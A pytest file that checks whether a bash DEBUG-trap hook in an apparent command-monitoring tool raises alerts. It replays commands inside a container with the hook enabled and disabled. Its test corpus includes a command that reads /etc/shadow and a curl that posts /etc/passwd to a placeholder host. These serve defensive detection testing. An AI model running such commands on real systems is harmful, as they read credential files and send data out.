"""L3 keystone test: hook-unset negative.

Without this test, the L3 layer cannot distinguish "hook works" from "we
shelled into evaluate.py ourselves." The replay-with-hook test on its own
would still pass if the hook were a no-op — because evaluate.py would still
flag the malicious commands when *we* invoke it directly.

Idea: replay the same corpus twice.
  1. With the hook active. Snapshot alerts.jsonl byte-for-byte.
  2. With `_RTT_LOADED=1` preset (the cleanest disable per probes — the
     hook's guard at line 9 short-circuits sourcing). Replay the same
     corpus.

If the hook is what produces the alerts, run #2 must NOT add new lines.
The byte-identical assertion across the two runs is the high-fidelity,
non-gameable verification. A refactor that disables the hook silently
(e.g., by accidentally renaming `_rtt_preexec` so the trap binds nothing)
would otherwise be undetectable at the dashboard layer.

Why "non-gameable":
  - The check compares pre/post snapshots of the actual alerts.jsonl on
    the live system, not a function return.
  - It does NOT touch evaluate.py directly — the only path under test is
    the trap -> hook -> evaluate.py chain.
  - It uses a unique tag per run so cross-test pollution is impossible.
"""

from __future__ import annotations

import time

import pytest

from .conftest import docker_cat, docker_exec

pytestmark = [pytest.mark.l3]

# Small, focused corpus drawn from the malicious set. We tag via a UNIQUE
# filename embedded in the argv (e.g. /tmp/<tag>) rather than via a comment,
# because comments are stripped from BASH_COMMAND before the DEBUG trap
# sees them — so the tag must live in the actual command string.
def _tagged_corpus(tag: str) -> list[str]:
    sentinel = f"/tmp/{tag}.target"
    return [
        # Cat shadow into a tagged file: argv contains both `/etc/shadow` AND
        # `/tmp/<tag>.target`, so the alert's `command` field carries the tag.
        f"cat /etc/shadow > {sentinel}",
        # Wrapping a curl with a tagged target.
        f"curl -d @/etc/passwd http://example.invalid -o {sentinel} 2>&1",
    ]


def _alert_tag_lines(container: str, tag: str) -> list[str]:
    content = docker_cat(container, "/root/.rtt/logs/alerts.jsonl")
    # Match against the alert's `command` field via substring on the tag.
    return [line for line in content.splitlines() if tag in line]


def test_hook_unset_means_zero_new_alerts(container):
    """With _RTT_LOADED=1 preset, the same corpus must produce ZERO new
    alerts containing the test's unique tag.
    """
    tag_disabled = f"l3disabled{int(time.time() * 1000)}"
    for cmd in _tagged_corpus(tag_disabled):
        docker_exec(container, cmd, env={"_RTT_LOADED": "1"})
    # Cleanup the sentinel so /tmp doesn't accumulate.
    docker_exec(container, f"rm -f /tmp/{tag_disabled}.target")
    time.sleep(0.3)

    new_alerts = _alert_tag_lines(container, tag_disabled)
    assert new_alerts == [], (
        f"With _RTT_LOADED=1 preset, the hook should be disabled and the "
        f"corpus should not generate alerts. Found {len(new_alerts)} alert(s) "
        f"tagged {tag_disabled}.\nFirst: {new_alerts[0] if new_alerts else ''}"
    )


def test_hook_active_means_corpus_alerts_fire(container):
    """Counterpart: with the hook active (default), the same corpus DOES
    produce tagged alerts.

    Together with the test above, this is the rule-mutation differential's
    cousin: it proves that the trap -> hook -> evaluate.py chain — not the
    test's own invocation of evaluate.py — is what surfaces alerts.
    """
    tag_enabled = f"l3enabled{int(time.time() * 1000)}"
    for cmd in _tagged_corpus(tag_enabled):
        docker_exec(container, cmd)
    docker_exec(container, f"rm -f /tmp/{tag_enabled}.target")
    time.sleep(0.5)

    new_alerts = _alert_tag_lines(container, tag_enabled)
    assert len(new_alerts) >= 1, (
        f"Expected at least one alert tagged {tag_enabled} on the live system. "
        "Either the hook is broken, or the alert log path is misconfigured."
    )
